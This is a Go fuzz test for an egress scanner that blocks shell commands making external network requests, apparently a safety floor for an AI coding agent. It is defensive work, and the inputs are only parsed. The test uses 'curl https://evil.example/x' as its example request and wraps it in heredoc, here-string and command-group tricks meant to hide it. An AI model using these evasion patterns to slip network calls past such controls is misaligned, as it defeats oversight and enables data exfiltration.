package runtimefloor

import (
	"strings"
	"testing"
	"unicode/utf8"

	"github.com/Chachamaru127/claude-code-harness/go/pkg/shellscan"
)

// referenceEgressStops is the unified upper-bound reference for both
// differential and fuzz tests: the pre-#431 heuristic on the whole command, on
// its separated segments, or on any command substitution body.
//
// In TestEgress_DifferentialAgainstLegacy every curated case is also checked
// directly against legacyCheckEgress(cmd) alone, because well-formed shell
// commands do not hide a request behind glued punctuation (`"$(curl 0.AC)"` or
// `Curl&0.AAA`). Arbitrary fuzz inputs can, so the fuzz property compares
// against this segment- and substitution-aware upper bound.
func referenceEgressStops(cmd string, depth int) bool {
	if legacyCheckEgress(cmd).Stopped {
		return true
	}
	if depth > maxEgressDepth {
		return false
	}
	segments, _ := shellscan.Segments(cmd)
	texts := make([]string, len(segments))
	for i, segment := range segments {
		texts[i] = segment.Text
		if legacyCheckEgress(segment.Text).Stopped {
			return true
		}
	}
	if legacyCheckEgress(strings.Join(texts, "\n")).Stopped {
		return true
	}
	subs, _ := shellscan.CommandSubstitutions(cmd)
	for _, sub := range subs {
		if referenceEgressStops(sub, depth+1) {
			return true
		}
	}
	return false
}

// FuzzScanEgress checks the properties the floor relies on, over arbitrary
// text. The input is only ever parsed; no command is executed.
//
//   - it never panics and always gives the same answer for the same input;
//   - it never stops a command that referenceEgressStops allows;
//   - an external request remains stopped when arbitrary syntax appears after
//     it, or before it inside a closed heredoc, here-string, redirect, or
//     command group.
func FuzzScanEgress(f *testing.F) {
	for _, tc := range egressCases {
		f.Add(tc.cmd)
	}
	for _, seed := range []string{
		"", "'", `"`, "`", "$(", "<<", "<<<", "<<-EOF", "<<END-DOC", "<<'END OF DOC'",
		"$((1+2))", "a|b", "a&&b;c", "cat <<A <<B\nx\nA\ny\nB",
		"echo $(cat <<'EOF'\n)\nEOF\n)", "()", "f(){", "\\",
		"\x00", "\xff\xfe", "# curl https://evil.example/x", "echo \"$(\"",
	} {
		f.Add(seed)
	}

	f.Fuzz(func(t *testing.T, cmd string) {
		first := scanEgress(cmd, 0)
		if second := scanEgress(cmd, 0); first != second {
			t.Fatalf("non-deterministic decision for %q: %+v then %+v", cmd, first, second)
		}
		if first.Stopped && !referenceEgressStops(cmd, 0) {
			t.Fatalf("stricter than referenceEgressStops for %q", cmd)
		}

		const request = "curl https://evil.example/x"
		// 1. Arbitrary syntax after an external request.
		if d := scanEgress(request+" "+cmd, 0); !d.Stopped {
			t.Fatalf("request followed by %q was allowed", cmd)
		}
		// 2. Closed document heredoc before an external request: no body text
		// may corrupt the terminator and swallow the trailing request.
		if !strings.Contains(cmd, "HARNESS_FUZZ_END") {
			withHeredoc := "cat <<'HARNESS_FUZZ_END'\n" + cmd + "\nHARNESS_FUZZ_END\n" + request
			if d := scanEgress(withHeredoc, 0); !d.Stopped {
				t.Fatalf("closed heredoc before request was allowed for body %q", cmd)
			}
		}
		// 3. Here-string before an external request on the next line (when cmd
		// neither opens a heredoc nor ends with a line-continuation backslash).
		if !strings.Contains(cmd, "\n") && !strings.Contains(cmd, "<<") && !strings.HasSuffix(cmd, `\`) {
			withHereString := "cat <<< " + cmd + "\n" + request
			if d := scanEgress(withHereString, 0); !d.Stopped {
				t.Fatalf("here-string before request was allowed for %q", cmd)
			}
		}
		// 4. Grouping / redirect / multi-segment prefix before a trailing
		// request on its own line (so a '#' comment in cmd cannot comment out
		// the request, and without a heredoc opener or line-continuation '\').
		if !strings.Contains(cmd, "<<") && !strings.HasSuffix(cmd, `\`) {
			withPrefix := "( " + cmd + "\n) > /tmp/out\n" + request
			if d := scanEgress(withPrefix, 0); !d.Stopped {
				t.Fatalf("grouped/redirected prefix before request was allowed for %q", cmd)
			}
		}
		if utf8.ValidString(cmd) {
			if d := CheckCommand(request+" "+cmd, Context{}); !d.Stopped {
				t.Fatalf("CheckCommand allowed a request followed by %q", cmd)
			}
		}
	})
}
